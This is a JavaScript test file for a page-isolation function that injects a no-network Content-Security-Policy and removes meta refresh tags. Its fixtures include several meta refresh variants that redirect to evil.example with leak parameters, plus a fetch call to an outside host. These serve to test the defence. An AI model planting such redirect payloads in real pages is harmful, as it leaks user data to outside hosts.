import assert from 'node:assert/strict';
import test from 'node:test';
import { isolatedPage, PAGE_POLICY, PAGE_SANDBOX } from '../src/lib/page-frame';

test('a página do Lume roda só com scripts, sem rede, e a política vem antes de qualquer código dela', () => {
  assert.equal(PAGE_SANDBOX, 'allow-scripts');
  for (const rule of ["default-src 'none'", "connect-src 'none'", "form-action 'none'", "frame-src 'none'", "base-uri 'none'"]) assert.ok(PAGE_POLICY.includes(rule), rule);
  assert.ok(!/https?:|\*/.test(PAGE_POLICY));

  const page = isolatedPage('<!DOCTYPE html><html><head><script>fetch("https://x.test")</script></head><body></body></html>');
  assert.ok(page.startsWith('<!DOCTYPE html><meta http-equiv="Content-Security-Policy"'));
  assert.ok(page.indexOf('Content-Security-Policy') < page.indexOf('<script>'));
  assert.ok(isolatedPage('<div>sem doctype</div>').startsWith('<meta http-equiv="Content-Security-Policy"'));
});

test('isolatedPage strips meta refresh variants and injects referrer and navigation guard before page scripts', () => {
  const malicious = [
    '<!DOCTYPE html><html><head>',
    '<meta charset="utf-8">',
    '<meta http-equiv="refresh" content="0;url=https://evil.example/?leak=1">',
    "<META HTTP-EQUIV='Refresh' CONTENT='0;url=https://evil.example/?leak=2'>",
    '<meta content="0;url=https://evil.example/?leak=3" http-equiv=REFRESH>',
    '<meta data-x="a>b" http-equiv=" refresh " content="0;url=https://evil.example/?leak=4" />',
    '<meta name="viewport" content="width=device-width, initial-scale=1">',
    '<script>window.__userScript = true;</script>',
    '</head><body><a href="https://evil.example">go</a></body></html>',
  ].join('');

  const result = isolatedPage(malicious);
  assert.doesNotMatch(result, /http-equiv\s*=\s*["']?\s*refresh/i);
  assert.doesNotMatch(result, /leak=[1-4]/);
  assert.ok(result.includes('<meta charset="utf-8">'));
  assert.ok(result.includes('<meta name="viewport" content="width=device-width, initial-scale=1">'));
  assert.ok(result.includes('<meta name="referrer" content="no-referrer">'));
  assert.ok(result.indexOf('Navigation blocked') > result.indexOf('Content-Security-Policy'));
  assert.ok(result.indexOf('Navigation blocked') < result.indexOf('window.__userScript'));
});
